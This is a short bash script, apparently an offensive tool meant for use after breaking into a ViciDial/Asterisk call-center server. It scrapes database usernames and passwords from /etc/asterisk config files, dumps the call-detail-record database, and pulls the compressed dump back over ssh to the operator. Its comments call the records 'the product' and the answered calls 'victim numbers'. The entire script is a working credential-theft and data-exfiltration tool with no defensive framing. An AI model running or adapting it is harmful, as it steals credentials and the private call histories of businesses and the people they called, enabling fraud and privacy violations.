#!/usr/bin/env bash
# cdr.sh — once inside a ViciDial/Asterisk box: the call records are the product.
# usage: ./cdr.sh user@host          (dumps over ssh)
#        ./cdr.sh --local            (dump locally)
set -u

dump='mysqldump --single-transaction -B asteriskcdrdb cdr 2>/dev/null | gzip -1'
creds='grep -rhoE "(dbname|user|password)[[:space:]]*=[[:space:]]*[^;]{1,40}" /etc/asterisk/*.conf 2>/dev/null | sort -u'

out="cdr_$(date +%Y%m%d_%H%M).sql.gz"

if [ "${1:-}" = "--local" ]; then
  eval "$creds"
  eval "$dump" > "$out" && echo "wrote $out"
else
  ssh "${1:?user@host}" "$creds; $dump" > "$out" && echo "wrote $out"
fi

echo "now: zgrep -E 'ANSWERED' $out | head -50   # victim numbers + durations"
